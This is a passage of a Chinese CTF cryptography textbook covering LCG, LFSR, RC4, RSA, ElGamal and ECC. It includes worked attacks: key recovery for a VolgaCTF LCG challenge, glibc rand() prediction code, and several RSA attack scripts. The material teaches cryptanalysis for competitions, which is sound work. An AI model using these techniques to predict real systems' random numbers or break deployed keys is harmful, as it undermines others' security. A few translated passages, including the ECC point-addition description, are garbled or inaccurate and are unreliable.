在本节中，我们将介绍 CTF 中常见的线性同余生成器、线性反馈移位寄存器，以及基于非线性数组变换的流密码算法 RC4。

### 7.4.1 线性同余生成器 (LCG)

线性同余生成器 (LCG) 是一种简单易实现的算法，用于从线性函数生成随机数序列。标准 LCG 生成的序列满足以下公式。

![$$ {x}_{n+1}=\left({Ax}_n+B\right)\operatorname{mod}M $$](img/506531_1_En_7_Chapter_TeX_Equu.png)

其中`A`、`B`和`M`是常数，并且需要一个初始值`x[0]`作为种子。

从上述方程可以明显看出，LCG 的最大周期是`M`。

#### 7.4.1.1 利用已知序列破解 LCG

在已知`M`的情况下，由于 LCG 的方程是一个简单的线性关系，如果获得两个连续的`x[i]`，就可以建立关于`A`和`B`的方程。

![$$ {\displaystyle \begin{array}{l}{x}_{i+1}=\left({Ax}_i+B\right)\operatorname{mod}M\\ {}{x}_{j+1}=\left({Ax}_j+B\right)\operatorname{mod}M\end{array}} $$](img/506531_1_En_7_Chapter_TeX_Equv.png)

因此，如果我们获得两对连续的`x[i]`，就可以解这个方程组来求解参数`A`和`B`。

如果`M`未知，那么我们至少需要 5 个连续的`x[i]`：

![$$ {\displaystyle \begin{array}{c}{d}_n={x}_{n+1}-{x}_n\\ {}{d}_{n+1}={x}_{n+2}-{x}_{n+1}=A\left({x}_{n+1}-{x}_n\right)={Ad}_n\operatorname{mod}M\\ {}{d}_{n+2}={x}_{n+3}-{x}_{n+2}=A\left({x}_{n+2}-{x}_{n+1}\right)={Ad}_{n+1}={A}²{d}_n\operatorname{mod}M\\ {}\therefore {d}_n{d}_{n+2}-{d}_{n+1}²=0\operatorname{mod}M\end{array}} $$](img/506531_1_En_7_Chapter_TeX_Equw.png)

因此，如果我们有五个或更多连续的`x[i]`，就可以通过计算上述第 4 个公式的最大公约数来找到`M`。

**示例 7.3**

VolgaCTF Quals 2015，该挑战提供了一个加密脚本和一个加密的 PNG 文件。加密脚本如下。

```python
import struct
import os

M = 65521

class LCG():
    def __init__(self, s):
        self.m = M
        (self.a, self.b, self.state) = struct.unpack('<3H', s[:6])

    def round(self):
        self.state = (self.a*self.state + self.b) % self.m
        return self.state

    def generate_gamma(self, length):
        n = (length + 1) / 2
        gamma = ''
        for i in xrange(n):
            gamma += struct.pack('<H', self.round())
        return gamma[:length]

def encrypt(data, key):
    assert(len(key) >= 6)
    lcg = LCG(key[:6])
    gamma = lcg.generate_gamma(len(data))
    return ''.join([chr(d ^ g) for d, g in zip(map(ord, data), map(ord, gamma))])

def decrypt(ciphertext, key):
    return encrypt(ciphertext, key)

def sanity_check():
    # …

if __name__ == '__main__':
    with open('flag.png', 'rb') as f:
        data = f.read()
    key = os.urandom(6)
    enc_data = encrypt(data, key)
    with open('flag.enc.bin', 'wb+') as f:
        f.write(enc_data)
```

该脚本使用流密码加密`flag.png`文件。

```python
struct.pack('<H', self.round())
```

从上面这行代码可以看出，LCG 的输出被打包为小端序的 2 字节整数，然后附加到密钥流中。我们已经知道，对于 LCG，模数`M`是 65521，而`A`和`B`没有给出。



已知一张 PNG 图片被加密，其前 8 个字节确定如下。
`89 50 4E 47 0D 0A 1A 0A`
随后我们可以进行已知明文攻击。读取`flag.enc.bin`的前 8 个字节，得到以下数据。
`99 CE 83 E9 5D E0 D8 E0`
将数据拆分为 2 字节的小端序序列，可得到以下明文对。
`(0x5089, 0xCE99)`
`(0x474E, 0xE983)`
`(0x0A0D, 0xE05D)`
`(0x0A1A, 0xE0D8)`
通过分别执行渐近线，可以得到密钥流的前四个值。
`40464, 44749, 59984, 60098`
由于存在`A`和`B`两个未知数，我们可以选择三个连续的密钥值。这里我们选择`x[1] = 40464`，`x[2] = 44749`，`x[3] = 59984`，并将其代入 LCG 方程：
![$$ 44749=\left(A\times 40464+B\right)\operatorname{mod}65521 $$](img/506531_1_En_7_Chapter_TeX_Equ3.png)
(7.3)
![$$ 59984=\left(A\times 44749+B\right)\operatorname{mod}65521 $$](img/506531_1_En_7_Chapter_TeX_Equ4.png)
(7.4)
方程 (7.4) 减去方程 (7.3)，我们得到
![$$ 15235=\left(A\times 4285\right)\operatorname{mod}65521 $$](img/506531_1_En_7_Chapter_TeX_Equ5.png)
(7.5)
求解模方程 (7.5)，我们得到
![$$ A=44882\operatorname{mod}65521 $$](img/506531_1_En_7_Chapter_TeX_Equx.png)
将其代入方程 (7.3)，我们得到
![$$ B=50579\operatorname{mod}65521 $$](img/506531_1_En_7_Chapter_TeX_Equy.png)
将`A`和`B`代入生成`x[1]`的方程：
![$$ 40464=\left(44882\times {x}_0+50579\right)\operatorname{mod}65521 $$](img/506531_1_En_7_Chapter_TeX_Equz.png)
因此，
![$$ {x}_0\equiv 37388\operatorname{mod}65521 $$](img/506531_1_En_7_Chapter_TeX_Equaa.png)
所以 6 字节的密钥是：
`52 AF 93 C5 0C 92`
将密钥替换回源程序，由于加密使用的是 XOR 操作，解密文件只需进行一次 XOR。
```python
#!/usr/bin/python
if __name__ == '__main__':
    with open('flag.png.bin', 'rb') as f:
        data = f.read()
    key = '\x52\xaf\x93\xc5\x0c\x92'
    enc_data = encrypt(data, key)
    with open('flag.png', 'wb+') as f:
        f.write(enc_data)
```
当你得到图 7.26 所示的 flag 图像时，解密成功。
![](img/506531_1_En_7_Fig26_HTML.png)

图 7.26

Flag

通常，方程 (7.5) 不一定有解。在这种情况下，模数`M` = 65521 是一个素数，这意味着对于 1 到 65520 之间的任何正整数，都存在一个关于`M`的逆元。如果我们遇到逆元不存在的情况，可能需要选择另一个明文。

#### 7.4.1.2 破解 Linux Glibc 的`rand()`函数-1

Linux GNU C 库中`rand()`函数的实现如下。
```c
int __random_r (struct random_data *buf, int32_t *result) {
    int32_t *state;
    if (buf == NULL || result == NULL)
        goto fail;
    state = buf->state;
    if (buf->rand_type == TYPE_0) {
        int32_t val = ((state[0] * 1103515245U) + 12345U) & 0x7fffffff;
        state[0] = val;
        *result = val;
    }
    else {
        …
    }
}
```
如你所见，当使用`rand_type_0`时，采用的是标准 LCG 算法：
![$$ {s}_i=\left(1103515245\times {s}_{i-1}+12345\right)\kern1em \operatorname{mod}\kern1em 2147483648 $$](img/506531_1_En_7_Chapter_TeX_Equab.png)
显然，当捕获到它产生的一个随机数时，就有可能预测出所有的随机数。由于 1103515245 和 2147483648 互质，可以得到逆元 1857678181，即
![$$ {s}_{i-1}=\left({s}_i-12345\right)\times 1857678181\kern1em \operatorname{mod}\kern1em 2147483648 $$](img/506531_1_En_7_Chapter_TeX_Equac.png)
这使得可以向前恢复随机数序列。

由于这种方法的安全性太弱，Glibc 中提供的`srand()`初始化函数已经放弃了`TYPE_0`，默认使用`TYPE_3`。

### 7.4.2 线性反馈移位寄存器 (LFSR)

移位寄存器是数字电路中常用的组件，用于将数据从一个位置移动到下一个位置，常用于生成串行信号。当生成的序列信号的随机性足够强时，它可以满足流密码中密钥流的需求。密码学中常用的线性反馈移位寄存器 (LFSR) 由一个移位寄存器和一个反馈函数组成，其中反馈函数是线性函数。在执行密钥流生成时，每次从移位寄存器中移出一位作为当前结果，而移入的位则由依赖于寄存器中某些位的反馈函数决定。LFSR 的基本结构如图 7.27 所示。
![](img/506531_1_En_7_Fig27_HTML.png)

图 7.27

线性反馈移位寄存器

为了获得 LFSR 的最大周期，即 n 位 LFSR 的 2n-1，反馈函数`F`的选择方式如下：选择 GF(2)上的一个 n 次本原多项式。例如，当 n=32 时，
![$$ {x}^{32}+{x}⁷+{x}⁵+{x}³+{x}²+x+1 $$](img/506531_1_En_7_Chapter_TeX_Equad.png)
那么`F`函数可以表示为
![$$ F={s}_{32}\oplus {s}_7\oplus {s}_5\oplus {s}_3\oplus {s}_2\oplus {s}_1 $$](img/506531_1_En_7_Chapter_TeX_Equae.png)
即反馈位由寄存器的第 32、7、5、3、2 和 1 位的 XOR 结果生成。这些位被称为抽头，具有最大周期的序列称为 m 序列。

#### 7.4.2.1 利用已知序列破解 LFSR

假设 LFSR 的长度为 n 位，当已知其长度为 2n 的输出时，如果方程组有解，则可以通过求解线性方程组完全获得 LFSR 的反馈函数，从而破解 LFSR。例如，考虑一个未知的 4 位 LFSR，我们有一个输出序列 10001010，由于 XOR 等同于模 2 加法，可以列出以下线性方程组。
![$$ \left\{\begin{array}{c}1{a}_0+0{a}_1+0{a}_2+0{a}_3\equiv 1\kern0.5em \operatorname{mod}\kern0.5em 2\\ {}0{a}_0+0{a}_1+0{a}_2+1{a}_3\equiv 0\kern0.5em \operatorname{mod}\kern0.5em 2\\ {}0{a}_0+0{a}_1+1{a}_2+0{a}_3\equiv 1\kern0.5em \operatorname{mod}\kern0.5em 2\\ {}0{a}_0+1{a}_1+0{a}_2+1{a}_3\equiv 0\kern0.5em \operatorname{mod}\kern0.5em 2\end{array}\right. $$](img/506531_1_En_7_Chapter_TeX_Equaf.png)
求解该方程组，我们得到
![$$ \left\{\begin{array}{c}{a}_0=1\\ {}{a}_1=0\\ {}{a}_2=1\\ {}{a}_3=0\end{array}\right. $$](img/506531_1_En_7_Chapter_TeX_Equag.png)
那么，反馈函数可以表示为。
![$$ F={s}_0\oplus {s}_2 $$](img/506531_1_En_7_Chapter_TeX_Equah.png)
因此，可以预测 LFSR 的序列。

#### 7.4.2.2 破解 Linux Glibc 的`rand()`函数-2



`rand()` 函数的另一部分实现如下。
```c
int __random_r (struct random_data *buf, int32_t *result) {
    int32_t *state;
    if (buf == NULL || result == NULL)
        goto fail;
    state = buf->state;
    if (buf->rand_type == TYPE_0) {
        … /* TYPE_0 */
    } else {
        int32_t *fptr = buf->fptr;
        int32_t *rptr = buf->rptr;
        int32_t *end_ptr = buf->end_ptr;
        uint32_t val;
        val = *fptr += (uint32_t) *rptr;
        /* Chucking least random bit */
        *result = val >> 1;
        ++fptr;
        if (fptr >= end_ptr) {
            fptr = state;
            ++rptr;
        } else {
            ++rptr;
            if (rptr >= end_ptr)
                rptr = state;
        }
        buf->fptr = fptr;
        buf->rptr = rptr;
    }
    return 0;
fail:
    __set_errno (EINVAL);
    return -1;
}
```
这种生成下一个随机数的方法是通过 `fptr` 和 `rptr` 将状态数组中的数字相加，然后除以二来实现的，这与线性反馈方法非常相似。在 `TYPE_3` 的情况下，状态数组的长度为 344，`fptr` 和 `rptr` 分别是当前索引减去 31 和当前索引减去 3，因此生成下一个随机数的函数实际上是一个如下的线性反馈方程。
![$$ {x}_i=\frac{s_{i-3}+{s}_{i-31}}{2} $$](img/506531_1_En_7_Chapter_TeX_Equai.png)
请注意，移入状态数组的数字不是生成的随机数，而是右移 1 位之前的数字，因此最后一位可以是 0 或 1。因此，在我们获得 32 个随机数之后，我们预测的下一个数字有 25% 的概率会出现 1 的误差，并且随着预测次数的增加，误差也会增大。然而，在大多数情况下，没有必要预测太多，所以 1 的误差就足够了，如果我们能继续获得随机数，我们可以在预测时进行修正以减少误差。

以下是一个在预测时修正随机数的简单演示。
```c
#include <stdio.h>
#include <stdlib.h>
#include <time.h>

int main() {
    int s[256] = {0}, i = 0;
    srand(time(0));
    for (i = 0; i < 32; i++) {
        s[i] = rand() << 1;
    }
    for (i = 32; i < 64; i++) {
        s[i] = s[i - 3] + s[i - 31];
        int xx = (unsigned int)s[i] >> 1;
        int yy = rand();
        printf("predicted %d, actual %d\n", xx, yy);
        if (yy - xx == 1) {
            s[i-3]++;
            s[i-31]++;
            s[i] += 2;
        }
    }
    return 0;
}
```

### 7.4.3 RC4

RC4 是一种特殊的流密码，由 Ronald Rivest 于 1987 年提出，曾用于有线等效保密协议（WEP），也是 TLS 中曾经使用的算法之一。RC4 使用 0-255 位的密钥生成一个流密钥，然后与明文进行异或运算以生成密文。RC4 算法因其强度和高计算效率而被广泛使用。

RC4 算法的伪代码（来自维基百科）如下。第一步是 KSA（密钥调度算法），根据输入密钥初始化状态数组 `S`。
```
for i from 0 to 255
    S[i] := i
endfor
j := 0
for( i=0 ; i<256 ; i++)
    j := (j + S[i] + key[i mod keylength]) % 256
    swap values of S[i] and S[j]
endfor
```
第二步是 PRGA（伪随机生成算法），修改状态数组并生成一个字节的流密钥。最后，我们将流密钥与明文进行异或运算以生成密文。
```
i := 0
j := 0
while GeneratingOutput:
    i := (i + 1) mod 256 // a
    j := (j + S[i]) mod 256 // b
    swap values of S[i] and S[j] // c
    k := S[(S[i] + S[j]) % 256]
    output K
endwhile
```

由于 RC4 是一种流密码算法，它也容易受到已知明文攻击。如果使用某个密钥加密 *n* 字节的数据，并且明文是已知的，那么就可以恢复出 n 字节的流密钥；如果这个密钥被重复使用，我们就可以解密其他密文。在实际攻击中，当密文的某些部分可预测时（例如 HTTP 消息的头部），经常使用已知明文攻击。

特别是，当输入密钥为 `[0, 0, 255, 254, 253, ..., 2]` 时，KSA 会将 `S` 修改为 `[0, 1, 2, ..., 255]`，然后输出的流密钥是 `S[(2*i) % 256]`，其重复周期非常短。此外，RC4 还有其他弱密钥，它们也能生成短周期的流密钥。因此，在实际使用 RC4 算法时，有必要预先检查密钥。

## 7.5 公钥密码学

### 7.5.1 公钥密码学简介

自从引入柯克霍夫原则和对称密码系统以来，密码学进入了现代密码学阶段。虽然成熟的分组密码和流密码具有出色的加密强度和效率，但对称密码系统存在一个不容忽视的问题——密钥的传输需要一个安全通道，否则如果密钥泄露，对称密码系统就不安全。此外，对称密码系统没有解决信息的认证和不可否认性问题。基于这些事实，1976 年 Whitfield Diffie 和 Martin Hellman 发表了他们的里程碑式文章 *New directions in cryptography*，为公钥密码系统奠定了基础，1977 年 Ron Rivest、Adi Shamir 和 Leonard Adleman 发明了一种至今仍广泛使用的公钥加密算法——RSA。

公钥密码学，也称为非对称密码学，其特点是加密和解密不再使用相同的密钥。用户会将一个密钥公开，而将另一个密钥保密，这两个密钥分别称为公钥和私钥。当消息的发送者选择使用接收者的公钥加密消息时，接收者收到消息后使用自己的私钥解密，从而保证消息的机密性；如果发送者使用自己的私钥对消息进行签名，接收者使用发送者的公钥验证摘要，这就起到了签名的作用，保证了消息的认证和不可否认性。

CTF 中常用的公钥加密算法是 RSA 算法，这是 CTF 参与者必须掌握的基础知识，CTF 也涉及一些与离散对数和椭圆曲线相关的密码系统。

### 7.5.2 RSA

#### 7.5.2.1 RSA 简介

RSA 是当今工程中应用最广泛的公钥加密算法之一。RSA 的安全性基于一个简单的数学事实：对于大素数 *p* 和 *q*，计算 *n* = *p* × *q* 非常简单，但当已知 *n* 时，分解因数以获得 *p* 和 *q* 则相当困难。

RSA 的基本算法如下：选择两个大素数，*p* 和 *q*（通常大于 512 位，且 *p* 不等于 *q*），并计算
![$$ n=p\times q $$](img/506531_1_En_7_Chapter_TeX_Equaj.png)
计算 *n* 的欧拉函数。
![$$ \varphi (n)=\varphi (p)\times \varphi (q)=\left(p-1\right)\times \left(q-1\right) $$](img/506531_1_En_7_Chapter_TeX_Equak.png)
选择一个与 *φ*(*n*) 互质的整数 *e*，并计算 *e* 的逆元 *d*，即
![$$ e\times d\equiv 1\kern0.5em \operatorname{mod}\kern0.5em \varphi (n) $$](img/506531_1_En_7_Chapter_TeX_Equal.png)
那么 `<n, e>` 是公钥，`<n, d>` 是私钥。为了在工程中加快加密速度，*e* 通常选择一个小但不太小的素数，例如 65537。

用 *m* 表示明文，*c* 表示密文，加密和解密操作如下。
![$$ {\displaystyle \begin{array}{c}c={m}^e\kern0.5em \operatorname{mod}\kern0.5em n\\ {}m={c}^d\kern0.5em \operatorname{mod}\kern0.5em n\end{array}}\kern1em \left(0\le m<\mathrm{n}\right) $$](img/506531_1_En_7_Chapter_TeX_Equam.png)
加密和解密的正确性证明如下。

我们将解密公式与加密公式结合：*c*^(*d*) mod *n* = *m*^(*ed*) mod *n*。

并且由于我们有 *ed* ≡ 1 mod *φ*(*n*)，我们假设 *ed* ≡ 1 + *kφ*(*n*)，其中 *k* 是一个非负整数。

当 *m* 和 *n* 不互质时，由于 0 ≤ *m* < *n*，那么 *m* = *hp* 或 *m* = *hq*。



令 `m` = `hp`，由于 `p` 和 `q` 是两个不同的素数且 `k` < `q`，因此 `kp` 和 `q` 互质。根据欧拉定理，我们有
$$ {(hp)}^{q-1}\equiv 1\kern0.5em \operatorname{mod}q $$
两边同时乘以 `hp`，得到
$$ {\left[{(hp)}^{q-1}\right]}^{k\left(p-1\right)}\times hp\equiv hp\kern0.5em \operatorname{mod}q $$
即
$$ {(hp)}^{k\varphi (n)+1}\equiv hp\kern0.5em \operatorname{mod}q $$
因此
$$ {(hp)}^{ed}\equiv hp\kern0.5em \operatorname{mod}q $$
我们将其改写为不含模运算的形式：
$$ {(hp)}^{ed}- hp= tq $$
由于左边含有因子 `p`，且 `q` 是素数，因此 `t` 必须能被 `p` 整除，从而有
$$ {(hp)}^{ed}= lpq+ hp $$
因为 `m` = `hp`，`n` = `pq`，`m`^(`ed`) = `nl` + `m`，所以
$$ {m}^{ed}\equiv m\kern0.5em \operatorname{mod}\kern0.5em n $$
当 `m` 和 `n` 互质时，根据欧拉定理，我们有
$$ {m}^{\varphi (n)}\equiv 1\kern0.5em \operatorname{mod}\kern0.5em n $$
因此
$$ {\displaystyle \begin{array}{c}{m}^{ed}\kern0.5em \operatorname{mod}\kern0.5em n={m}^{1+ k\varphi (n)}\kern0.5em \operatorname{mod}\kern0.5em n=m\times {m}^{k\varphi (n)}\kern0.5em \operatorname{mod}\kern0.5em n\\ {}=m\times {1}^k\kern0.5em \operatorname{mod}\kern0.5em n\\ {}=m\end{array}} $$
这证明了 RSA 解密的正确性。

通常，CTF 中的 RSA 相关挑战会提供参与者用于加密的公钥或加密脚本以及密文，同时要求参与者计算出正确的明文。有时 RSA 挑战会与其他类别的挑战相结合，包括但不限于与二进制逆向或流量分析相结合。RSA 需要对大整数进行高精度运算，建议使用 Python 编写脚本，并使用`gmpy2`或`Sagemath`。

### 7.5.2.2 RSA 的常见攻击

1.  **因式分解**

由于 RSA 私钥的生成仅使用了`p`、`q`和`e`，如果成功恢复了`p`和`q`，那么私钥模数`d`也可以被计算出来。如果`n`的大小不是太大（不超过 512 位），建议首先尝试因式分解方法。常用的因式分解辅助工具包括`SageMath`、`Yafu`和`factordb`（一个在线阶乘搜索网站）。此外，如果`p`和`q`满足某些特殊关系，我们应该考虑使用一些特定方法恢复`p`和`q`来破解 RSA。例如，如果`p`和`q`的差值非常小（`q`是`p`的下一个素数），我们可以使用暴力破解和以下事实来分解`n`：
$$ {\left(\frac{p+q}{2}\right)}²- pq={\left(\frac{p-q}{2}\right)}² $$
对于小型 RSA 公钥 `<n, e>` = `<16422644908304291, 65537>`，由于`n`的值较小，考虑使用因式分解方法。在`Yafu`中执行`factor(16422644908304291)`会得到以下输出。
```
>> factor(16422644908304291)
fac: factoring 16422644908304291
fac: using pretesting plan: normal
fac: no tune info: using qs/gnfs crossover of 95 digits
div: primes less than 10000
rho: x² + 3, starting 1000 iterations on C17
rho: x² + 2, starting 1000 iterations on C17
rho: x² + 1, starting 1000 iterations on C17
Total factoring time = 0.0092 seconds

***factors found***
P9 = 134235139
P9 = 122342369
ans = 1
```
使用`gmpy2`，可以计算出私钥`d`的值。
```
>>> p = 122342369
>>> q = 134235139
>>> n = p * q
>>> e = 65537
>>> phi = (p-1) * (q-1)
>>> d = gmpy2.invert(e, phi)
>>> d
mpz(8237257961022977)
```

2.  **低公钥指数与小明文**

例如，考虑以下情况：`n` = 100000980001501，`e` = 3，`m` = 233，则`pow(m, e)` = 12649337，这仍然小于`n`。在这种情况下，可以通过计算 12649337 的立方根来恢复明文。

如果加密后的`c`大于`n`但不是太大，由于`pow(m, e)` = `kn` + `c`，你可以枚举`k`，然后计算 e 次方根，直到 e 次方根为整数。例如，当`n`和`e`与上述相同，但`m` = 233333 时，我们有`c` = `pow(m, e, n)` = 3524799146410。

使用 Python 枚举`n`的系数`k`的代码如下。
```
>>> n = 100000980001501
>>> e = 3
>>> c = 3524799146410
>>> k = 0
>>> while (gmpy2.iroot(c + k * n, e)[1] == False):
...     k += 1
>>> print k, c + k * n, gmpy2.iroot(c + k * n, e)[0]
127 12703649259337037 233333
```
如你所见，当`k` = 127 时，立方根是整数，我们找到了明文，233333。

3.  **共模攻击**

如果一个 RSA 密码系统使用相同的`n`，不同的公钥指数`e[1]`和`e[2]`（其中`e[1]`和`e[2]`互质），并对相同的明文进行加密以获得密文`c[1]`和`c[2]`，那么我们可以在不知道私钥的情况下计算出明文`m`。
$$ {\displaystyle \begin{array}{l}{c}_1={m}^{e_1}\kern0.5em \operatorname{mod}\kern0.5em n\\ {}{c}_2={m}^{e_2}\kern0.5em \operatorname{mod}\kern0.5em n\end{array}} $$
由于`e[1]`和`e[2]`互质，则
$$ {xe}_1+{ye}_2=1\kern3em x,y\in Z $$
其中`x`和`y`可以通过扩展欧几里得算法求解。由上述等式可得
$$ {c}_1^x\times {c}_2^y\kern0.5em \operatorname{mod}\kern0.5em n={m}^{xe_1}\times {m}^{ye_2}\kern0.5em \operatorname{mod}\kern0.5em n={m}¹\kern0.5em \operatorname{mod}\kern0.5em n=m $$
因此，我们可以恢复明文。例如，考虑以下场景。
```
n = 21247716666082165009723327736827271181397595459782678430106761351699
e1 = 65537
e2 = 100003
m = 23333333333333333333333333
c1 = 18887564582487144429813257569011655623836310193226497811174858766355
c2 = 20606080979023683286301324839323159515999485609783974066646158762676
```
首先，我们使用扩展欧几里得算法在`xe[1]` + `ye[2]` = 1 中找到`x`和`y`。
```
>>> g, x, y = gmpy2.gcdext(e1, e2)
>>> x, y
(mpz(-20737), mpz(13590))
```
然后计算 $$ {c}_1^x\times {c}_2^y\kern0.5em \operatorname{mod}\kern0.5em n $$。
```
>>> pow(c1, x, n) * pow(c2, y, n) % n
mpz(23333333333333333333333333L)
```
由于扩展欧几里得算法的时间复杂度为`O(log n)`，即使`n`非常大，此方法仍然有效。在 CTF 中，如果你遇到只有一个明文但使用多个`e`加密的情况，应首先考虑使用共模攻击。

4.  **Hastad 广播攻击**



对于相同的明文`m`，如果有人使用相同的公钥指数`e`和不同的模数`n[1]`、`n[2]`、...、`n[i]`，从而产生`i`（`i ≥ e`）个密文，我们可以使用中国剩余定理来推导出明文。假设我们有：
$$ \left\{\begin{array}{l}{c}_1={m}^e\kern0.5em \operatorname{mod}\kern0.5em {n}_1\\ {}{c}_2={m}^e\kern0.5em \operatorname{mod}\kern0.5em {n}_2\\ {}\cdots \\ {}{c}_i={m}^e\kern0.5em \operatorname{mod}\kern0.5em {n}_i\end{array}\right. $$
通过使用中国剩余定理，我们可以得到一个满足以下条件的`c[x]`：
$$ {c}_i\equiv {m}^e\kern0.5em \operatorname{mod}\kern0.5em \prod \limits_{j=1}^i{n}_j $$
当`i ≥ e`时，`m`小于所有的`n`，那么所有`n`的乘积必然大于`m^(e)`，因此我们可以直接计算`c[x]`的 e 次方根来恢复明文`m`。

考虑以下情况。
```
n1 = 15531155256715702473857617704486808708718149144340218293989572553
n2 = 4665876664449238167503227140673941051177208287344383452644505383
n3 = 21183715744016961916768204882841616031088804561756503460509763179
e = 3
m = 23333333333333333333333333333333333333333333
c1 = 3545246357420027751080801513596354805792507454079198980994208613
c2 = 2707010410568402623621857261477803260225040847370109587024036966
c3 = 9988366267699268191504634643058847989157961583452909799090445547
```

以下是一个使用 Hastad 广播攻击求解`n`的演示。
```python
def crt(a, n):
    sum = 0
    prod = reduce(lambda a, b: a*b, n)
    for n_i, a_i in zip(n, a):
        p = prod / n_i
        sum += a_i * gmpy2.invert(p, n_i) * p
    return sum % prod

n = [n1, n2, n3]
c = [c1, c2, c3]
x = crt(c, n)
print gmpy2.iroot(x, e)
##### (mpz(23333333333333333333333333333333333333333333L), True)
```

如你所见，我们已经成功求解出了明文。

在 CTF 中，如果看到使用相同的`e`和不同的`n`进行多次加密，且`e`较小，密文数量不少于`e`，就应该考虑使用此方法。

### 7.5.2.2 低私钥指数（Wiener 攻击）

1989 年，Michael J. Wiener 发表了《对短 RSA 私钥指数的密码分析》，提出了一种基于连分数攻击具有低私钥指数`d`的 RSA 的方法。Wiener 提出，如果`ed = 1 + kφ(n)`，当`q < p < 2q`时，满足
$$ d&lt;\frac{1}{3}{n}^{\frac{1}{4}} $$
那么，通过搜索连分数`e/N`的收敛项，可以有效地找到`k/d`，从而恢复出正确的`d`。

目前，已有成熟的此类攻击实现。例如，GitHub 上有一个可用的实现：[`github.com/pablocelayes/rsa-wiener-attack`](https://github.com/pablocelayes/rsa-wiener-attack)。考虑以下 RSA 公钥。
```
n = 154669541286774112800350345370909838892196173691617426023040329852908193564023067943
e = 2702993571650777060698579724900044231559809907862476240831366414804737810584549617
##### e,n,d = RSAvulnerableKeyGenerator.generateKeys(1024)
##### 注释掉上面一行
e,n = 2702993571650777060698579724900044231559809907862476240831366414804737810584549617,154669541286774112800350345370909838892196173691617426023040329852908193564023067943
```

运行后，可以成功求解出`d`：
```
d = 246752465
```

在 CTF 中，如果提供的公钥`e`非常大，那么由于`e, d`在乘积中地位相等，`d`的值很可能很小，此时应尝试此方法。

### 7.5.2.3 Coppersmith 部分明文攻击

此方法由 Don Coppersmith 提出，允许在已知明文高位比特的情况下攻击 RSA，即`m = m[0] + x`，且`m[0]`已知。此攻击也可扩展到已知明文低位比特的场景。该攻击的详细实现可在[`github.com/mimoo/RSA-and-LLL-attacks`](https://github.com/mimoo/RSA-and-LLL-attacks)找到。

### 7.5.2.4 RSA LSB Oracle

这是一种侧信道攻击方法。如果你能控制解密过程，并使用相同的未知私钥解密任意密文并捕获明文的最后一位，那么你可以使用此攻击方法在`O(log n)`次迭代内解密出相应的明文。

由于我们有`c = m^(e) mod n`，那么将`c`乘以`2^(e) mod n`，发送给服务器，服务器解密后，你得到
$$ {\left({m}^e{2}^e\right)}^d\kern0.5em \operatorname{mod}\kern0.5em n={(2m)}^{ed}\kern0.5em \operatorname{mod}\kern0.5em n=2m\kern0.5em \operatorname{mod}\kern0.5em n $$
显然，`2m`是一个偶数，即最后一位是 0。由于`0 < m < n`，我们得到`0 < 2m < 2n`，因此`2m mod n`有两个可能的候选值：
$$ {\displaystyle \begin{array}{c}2m,0&lt;2m&lt;n\\ {}2m-n,n\le 2m&lt;2n\end{array}} $$
其中，当结果为`2m`或`2m-n=0`时是偶数，其他情况是奇数。因此，可以通过奇偶性（即所得结果的最后一位）来确定`m`与`n/2`的关系：当所得结果为偶数时，`0 < m ≤ n/2`，否则`n/2 < m < n`。一旦确定了`m`与`n/2`的关系，我们就可以确定`m`的最高有效位是 0 还是 1。其思想是逐步缩小搜索空间，逐位恢复`m`的值。

该算法可以用以下伪代码描述。
```
l = 0
r = n
while (l != r):
    c = c * pow(2, e, n) % n
    if get_m_lsb(c) == 0:
        r = (l + r) / 2
    else:
        l = (l + r) / 2
```

### 7.5.2.5 RSA 总结

由于 RSA 既简单又常用，针对它的攻击方法多种多样。由于篇幅限制，这里只介绍最简单的一些。如果你想了解更多关于 RSA 的攻击方法，我们推荐阅读这篇综述：《对 RSA 密码系统的二十年攻击》。也有许多现成的攻击实现，例如 RsaCtfTool（[`github.com/Ganapati/RsaCtfTool`](https://github.com/Ganapati/RsaCtfTool)）和前述的[`github.com/mimoo/RSA-and-LLL-attacks`](https://github.com/mimoo/RSA-and-LLL-attacks)。

### 7.5.3 离散对数

#### 7.5.3.1 ElGamal 和 ECC

ElGamal 加密是一种基于离散对数的公钥密码系统。其密码学安全性基于以下事实：如果`p`是一个大素数，`g`是乘法群`Zp*`的生成元，选择一个随机数`x`并计算`g^(x) mod p ≡ y`相对简单。然而，如果已知`g`、`p`和`y`，要反向找到`x`（即`Zp*`的离散对数）则很困难。

ElGamal 的密钥生成规则如下：选择一个大素数`p`和`Zp*`，并确保`p-1`（`ord(p)`）有一个大的素因子，选择`Zp*`的生成元`g`，选择一个随机整数`k`（`0 < k < p−1`），并计算
`y = g^(k) mod p`，即得到公钥`(p, g, y)`，私钥为`k`。

加密时，生成一个随机整数`r`（`0 < r < p−1`），密文`(y1, y2)`为`(g^(r) mod p, my^(r) mod p)`，其中`m`是明文。

解密时，使用私钥`k`计算
$$ {\left({y}_1^k\right)}^{-1}{y}_2\kern0.5em \operatorname{mod}\kern0.5em p={\left({g}^{rk}\right)}^{-1}{my}^r\kern0.5em \operatorname{mod}\kern0.5em p=m $$
其中-1 次幂运算表示在`Zp*`上的逆元。

ECC（椭圆曲线密码学）是一种用于计算椭圆曲线上整数点（坐标均为整数的点）的公钥密码方案。ECC 也基于离散对数问题的困难性，但与 ElGamal 不同，它基于椭圆曲线加法群上的离散对数。



在密码学中，椭圆曲线是定义在有限域上的一条平面曲线，其上所有点都满足方程 `y² = x³ + ax + b`（其中 `(4*a² + 27*b²) mod p ≠ 0`）。对于椭圆曲线上的一个点 `P = (x, y)`，点的加法定义为：过点 `P` 的切线与椭圆曲线相交于另一点 `R`，过点 `R` 作平行于 y 轴的直线与曲线相交于点 `Q`，则 `P + R = Q`。点的乘法定义为：`nP` 等价于 `n` 个 `P` 相加。如果 `nP` 能表示椭圆曲线上的所有点，则称 `P` 是该椭圆曲线的一个生成元，而使 `nP` 成为无穷远点的最小 `n` 称为 `G` 的阶。容易看出，当已知 `n` 和 `P` 时，计算 `nP` 非常容易，但当已知 `nP` 和 `P` 时，求解 `n` 则非常困难。ECC 算法正是基于这一困难性。

ECC 的密钥生成过程如下：选择一条公开的椭圆曲线 `E` 及其生成元 `G`，选择一个正整数 `n`，计算 `P=nG`，将 `P` 作为公钥，`n` 作为私钥。

加密时，选择一个小于 `E` 阶的随机正整数 `k`，计算 `kG = (x[1], y[1])`，将消息编码为 `E` 上的一个点 `M`，并计算 `M + kP = (x[2], y[2])`，其中 `P` 是公钥。加密结果为 `((x[1], y[1]), (x[2], y[2]))`。解密时，通过计算 `n(x[1], y[1]) = nkG = kP` 并从 `(x[2], y[2])` 中减去 `kP`，即可得到明文消息 `M`。

